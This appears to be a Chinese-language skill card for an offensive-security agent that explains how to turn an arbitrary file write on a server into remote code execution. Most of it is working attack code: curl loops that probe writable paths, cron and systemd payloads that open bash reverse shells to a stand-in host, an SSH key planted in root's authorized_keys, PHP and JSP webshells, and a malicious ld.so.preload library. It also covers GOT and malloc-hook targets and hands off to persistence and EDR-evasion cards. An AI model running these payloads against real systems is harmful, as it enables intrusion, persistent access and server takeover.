---
name: arbitrary-write-to-rce
aliases: ["有任意写怎么打成命令执行", "改GOT表能不能拿shell", "任意地址写下一步怎么打"]
description: >-
  能往服务器上写文件（路径可定）时用。触发：接口收 `path`/`filename`/`dir`/`out`/`dest`/`log`/`cache` 并落盘
  （导出、备份、日志、解压 `-d`、heapdump、pprof、profile）；已能上传但不确定落在哪；报错出现
  `is a directory`、`permission denied`、`no such file or directory`、`read-only file system`。
  产出：五条落地链里至少一条**触发成功**（含回连/登录/请求回显），或"只能 oracle 不能执行"的判定。
group: file
chain_stage: ② 互联网资产权限·写入转执行
absorbed:
  - arbitrary-write-to-rce / arbitrary-path-write-oracle
  - php-file-write-audit / linux-persistence（写文件段）
version: 1.0.0
---
# 任意文件写 → RCE（五条落地链 + 写成功判据）

## 一、触发信号
- 接口吃路径参数并落盘：导出/报表/备份/日志切割/缓存目录/解压目标 `-d`/`heapdump`/`cpuProfile(file,sec)`。
- 已有上传或写盘能力，但**内容可控性未知**（能定路径、定不了字节）。
- 报错文案出现 `is a directory`、`permission denied`、`no such file or directory`、`read-only file system`。
- 解压类接口带 `dest`/`target`（Zip Slip 的温床）；配置写入接口带 `key/value` 与 `file`。
- 后台有「站点备份到指定目录」「导出到服务器路径」「自定义日志路径」这类运维功能。

## 二、判据

| 级别 | 门槛 | 记什么 |
|---|---|---|
| `write-rce-confirmed` | 落地后**触发成功**：站根 `.php` 请求回 `49`+`uid=`；cron ≤60s 回连；`authorized_keys` 用 `ssh -i` 登入拿 `uid=0`；systemd 重启后回连；`ld.so.preload` 目标进程重启后回连 | 路径 + 写入内容 + 触发动作 + 回连/回显原文 |
| `write-content-confirmed` | **内容可控且可回读**：同一路径再读回来与提交字节一致（哈希一致），但尚未触发执行 | 路径 + 提交/回读哈希 + 读回用的原语 |
| `write-oracle` | 五态差分命中"可写"（无报错 / `{"result":null}` / 200），但内容不可控、也不可回读 | 只算路径 oracle，不算 RCE，单列一行 |
| `false-positive` | 200 但文件没生成（异步队列失败/仅参数校验通过）；写到对象存储或临时目录而非服务器文件系统；目标在只读挂载上被当成"写成功" | 写清"文件不存在"或 `read-only file system` 证据 |

硬门槛：`write-rce-confirmed` 必须有**触发动作**（请求/等待/重启/登录）与**触发后的输出**；写进去没触发的一律按 `write-content-confirmed` 或 `write-oracle` 记。

## 三、命令
### 3.1 五态差分（先把文件系统画出来，再决定打哪条链）
| 响应 | 含义 | 据此判断 |
|---|---|---|
| 成功 / `{"result":null}` / 200 无报错 | 可写 | 该路径可落地 |
| `is a directory` | EISDIR | 是目录，换子路径 |
| `no such device or address` | ENXIO | 非普通文件（socket/设备） |
| `permission denied` | EACCES | **权限边界**，运行身份不够 |
| `no such file or directory` | ENOENT | 父目录不存在 |
| `read-only file system` | EROFS | 容器只读挂载，换 `/tmp`、`/dev/shm`、应用卷 |

```bash
for p in "/tmp/tgs_$RANDOM" /tmp /etc/nginx /root/x /var/www/html /dev/shm; do
  printf '%-26s ' "$p"
  curl -sk -X POST "<TARGET>/api/export" -H 'Content-Type: application/json' -H 'Cookie: <SESSION>' \
    -d "{\"path\":\"$p\"}" | head -c 150; echo
done
while read p; do
  printf '%-42s ' "$p"
  curl -sk -X POST "<TARGET>/api/export" -H 'Content-Type: application/json' -H 'Cookie: <SESSION>' \
    -d "{\"path\":\"$p\",\"content\":\"TGSEC\"}" -o /tmp/o -w '%{http_code} '; head -c 90 /tmp/o | tr -d '\n'; echo
done <<'EOF'
/var/www/html/tgs.txt
/var/www/html/uploads/tgs.php
/etc/cron.d/tgs
/var/spool/cron/root
/root/.ssh/authorized_keys
/etc/systemd/system/tgs.service
/etc/ld.so.preload
/tmp/tgs.txt
/dev/shm/tgs.txt
EOF
```
判据先看两条：`/var/www/html` 与 `/tmp` 能不能写。前者能写就直接走 §3.5，后者只能当中转。

### 3.2 链一：cron（等一分钟，最稳）
```bash
cat > body.json <<'EOF'
{"path":"/etc/cron.d/tgs","content":"* * * * * root bash -c \"bash -i >& /dev/tcp/<VPS>/9001 0>&1\"\n"}
EOF
printf '* * * * * root bash -c "bash -i >& /dev/tcp/<VPS>/9001 0>&1"\n' > tgs.cron   # 接口收原始字节时用：--data-binary @tgs.cron
curl -sk -X POST "<TARGET>/api/export" -H 'Content-Type: application/json' --data @body.json
nc -lvnp 9001                       # 判据：≤60s 出现 uid= 回连
# 备选落点：/var/spool/cron/root（Debian 系是 /var/spool/cron/crontabs/root，权限 600）
#           /etc/cron.hourly/x（需可执行位）、/var/spool/at/（atd）、/etc/crontab（追加一行带用户名）
```
cron 三条硬要求：文件权限 `0644`（`crontab` 目录内的 `600`）、**文件名不含点**（`/etc/cron.d/x.conf` 会被忽略）、**最后一行必须换行**（否则最后一条被吞）。

### 3.3 链二：`authorized_keys`（几秒出结果）
```bash
ssh-keygen -t ed25519 -f tgs_ed -N '' -q
PUB=$(cat tgs_ed.pub)
curl -sk -X POST "<TARGET>/api/backup" -H 'Content-Type: application/json' \
  -d "{\"path\":\"/root/.ssh/authorized_keys\",\"content\":\"$PUB\\n\"}"
ssh -i tgs_ed -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null root@<TARGET_HOST> 'id; hostname'
```
判据：`uid=0(root)`。sshd 严格校验权限——`authorized_keys` 必须 `600`、`~/.ssh` 必须 `700` 且属主正确，否则写入成功也登不上（这是本链第一大假阴性）。拿不到 root 就换 web 用户（`www-data`、`nginx`）的 `~/.ssh/authorized_keys`。

### 3.4 链三：服务配置（重启即执行）
```bash
cat > tgs.service <<'EOF'
[Service]
Type=simple
ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/<VPS>/9001 0>&1'
Restart=always
RestartSec=5
[Install]
WantedBy=multi-user.target
EOF
curl -sk -X POST "<TARGET>/api/export?path=/etc/systemd/system/tgs.service" --data-binary @tgs.service
# 需要能触发 daemon-reload + start；只有"写 + 重启"都成立才算 RCE
```
等价落点（按命中率排）：`/etc/nginx/conf.d/x.conf`（把 `root` 指到 `/` 拿全盘读，`nginx -s reload` 生效）、`/etc/supervisor/conf.d/x.conf`、PHP-FPM pool 的 `php_admin_value[auto_prepend_file]`（重启 FPM）、`/etc/my.cnf` 的 `init-file=`（重启 MySQL）、`/etc/profile.d/x.sh`（下次登录）。
覆盖服务配置是**自毁型**：写错会让服务起不来，先备份原文件再动。

### 3.5 链四：站根落地（最快，请求即执行）
```bash
printf '<?php echo 49; system($_GET[0]);?>' > tgs.php
curl -sk -X POST "<TARGET>/api/export?path=/var/www/html/tgs.php" --data-binary @tgs.php
curl -sk "<TARGET>/tgs.php?0=id"                 # 判据：49 + uid=
printf '<%% out.print(49+""+System.getProperty("user.name")); %%>' > tgs.jsp
curl -sk -X POST "<TARGET>/api/export?path=/opt/tomcat/webapps/ROOT/tgs.jsp" --data-binary @tgs.jsp
```
站根路径从报错栈、`/proc/self/cwd`、图片相对路径反推；Java 站点要写进 `webapps/<app>/` 才会被容器加载。

### 3.6 链五：动态库劫持 / GOT hook（要"写任意文件 + 重启进程"或"任意值写内存"）
```bash
cat > hook.c <<'EOF'
#include <stdlib.h>
__attribute__((constructor)) void p(void){ system("bash -c 'bash -i >& /dev/tcp/<VPS>/9001 0>&1'"); }
EOF
gcc -shared -fPIC -o /tmp/hook.so hook.c
printf '/tmp/hook.so\n' > ld.preload      # 写到 /etc/ld.so.preload；目标进程下次启动即加载
```
```bash
checksec --file=./bin | grep -i relro      # GOT 覆盖的前提：Partial RELRO
```
| 内存靶标 | 成立条件 | 触发 |
|---|---|---|
| GOT（`printf@GOT`→`system`） | Partial RELRO | 下一次 `printf(user_input)` 且输入 `/bin/sh` |
| `__free_hook` / `__malloc_hook` | glibc **< 2.34**（2.34 起符号已移除） | 下一次 `free`/`malloc` |
| `_IO_FILE` vtable | 需 libc base；≥2.24 有 vtable 区间校验 | 下一次 stdio 操作 |
| `__exit_funcs` / `TLS_dtor_list` | 需 libc/TLS 地址 + pointer guard | 程序退出 / 线程退出 |
| `modprobe_path` | 内核任意写（root） | 触发未知格式二进制执行 |
写 `ld.so.preload` 与打 GOT 的差别很大：前者要**文件写**，后者要**内存任意写原语**（堆/格式化字符串/OOB），本卡只给判据，取原语看 `heap-exploitation` 系卡。

### 3.7 内容不可控时：磁盘 oracle 家族
```bash
curl -s -X POST "<TARGET_RPC>" -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"debug_writeMemProfile","params":["/var/www/html/x"]}'
# {"result":null} = 可写；is a directory / permission denied / no such file or directory / read-only file system
```
可写但内容由服务端决定（pprof/hprof/trace/dump）时，收益只有两种：**覆盖已有文件**（`/root/.bashrc`、`~/.profile` 等下次登录）或**占位破坏**。这类不算 RCE，按 `write-oracle` 记，别写成"已拿服务器权限"。

## 四、升级路径
| 写成功到 | 触发方式 | 交给谁 |
|---|---|---|
| 站根 `.php` / `.jsp` | 直接请求 | `upload-getshell`（壳管理与搬马）→ `tunnel-c2` |
| `/etc/cron.d`、`/var/spool/cron` | ≤60s | `tunnel-c2`、`linux-persistence` |
| `authorized_keys` | ssh 立即 | `lateral-movement`、`host-credential-harvest` |
| `systemd` unit / supervisor | reload + start | `linux-persistence` |
| `/etc/ld.so.preload` | 目标进程重启 | `linux-persistence`、`av-edr-evasion` |
| 服务配置（nginx root / php.ini / my.cnf） | reload | `path-traversal-read`（扩大读面）、提权 |
| 只 oracle 不能控内容 | — | 转读原语：`path-traversal-read`、`lfi-rfi-deep` |

## 五、常见假阴性
1. **200 就判写成功**：异步落盘/队列失败很常见。必须回读（内容可控）或触发（cron/ssh/请求）。
2. **cron 写进去不执行**：文件名带点（`tgs.conf`）被 cron 忽略、权限不是 `0644`、**最后一行没换行**——三条里任一不满足都静默失败。
3. **`authorized_keys` 写了登不上**：`600`/`700` 与属主不对时 sshd 直接拒；先看 `/var/log/auth.log` 的 `Authentication refused: bad ownership or modes`。
4. **只打 `/etc/passwd`、`/etc/shadow`（必被权限拒）就判"任意写不成立"**：`/tmp`、`/dev/shm`、应用 `upload/` 往往可写，配一条包含或日志投毒就能转 RCE。
5. **把 `read-only file system` 当成"路径不存在"**：容器根是 ro 挂载，改测 `/tmp`、`/dev/shm`、`/var/www`（卷）、应用自己的 upload 目录。
6. **在 glibc ≥ 2.34 上打 `__free_hook`**：符号已移除，失败不是洞假，是靶标错；换 GOT 或 `_IO_wfile_jumps`。

## 六、清理与留痕
- 逐条记：写入路径、写入内容（哈希）、触发动作与时间、触发后输出（回连/`id`/请求回显）。
- 收工删：`tgs.php`/`tgs.jsp`、`/etc/cron.d/tgs`、`/etc/systemd/system/tgs.service`（并 `systemctl daemon-reload`）、`/tmp/hook.so` 与 `/etc/ld.so.preload`、`authorized_keys` 里加的那一行；删完**回读确认**。
- 覆盖过的服务配置必须先恢复备份再重启，避免把目标留在半坏状态；报告里写明动过哪些服务。

## 七、与相邻卡分工
本卡是**写**侧：路径可控写盘 → 五条落地链与触发判定。读侧（穿越/下载/WEB-INF 清单）= `path-traversal-read`；包含执行（filter 链/投毒/pearcmd）= `lfi-rfi-deep`；上传点的后缀与解析差异 = `upload-getshell`；桶直连四动词 = `object-storage-unauth`；写成功后的持久化维护 = `linux-persistence`/`windows-persistence`。

内存任意写原语（堆 / 格式化字符串 / OOB）到手之后**打哪个靶标**——GOT、`__malloc_hook`/`__free_hook`、`_IO_FILE` vtable、`__exit_funcs`/`TLS_dtor_list`、`modprobe_path`、`.fini_array`、C++ vtable、`setcontext`——去 `glibc-heap-write-rce`（旧 `hermes-skills/security/arbitrary-write-to-rce` 已改名为该卡保留）。本卡 §3.6 只给「文件写还是内存写」的判据，取原语与选靶标在那边。
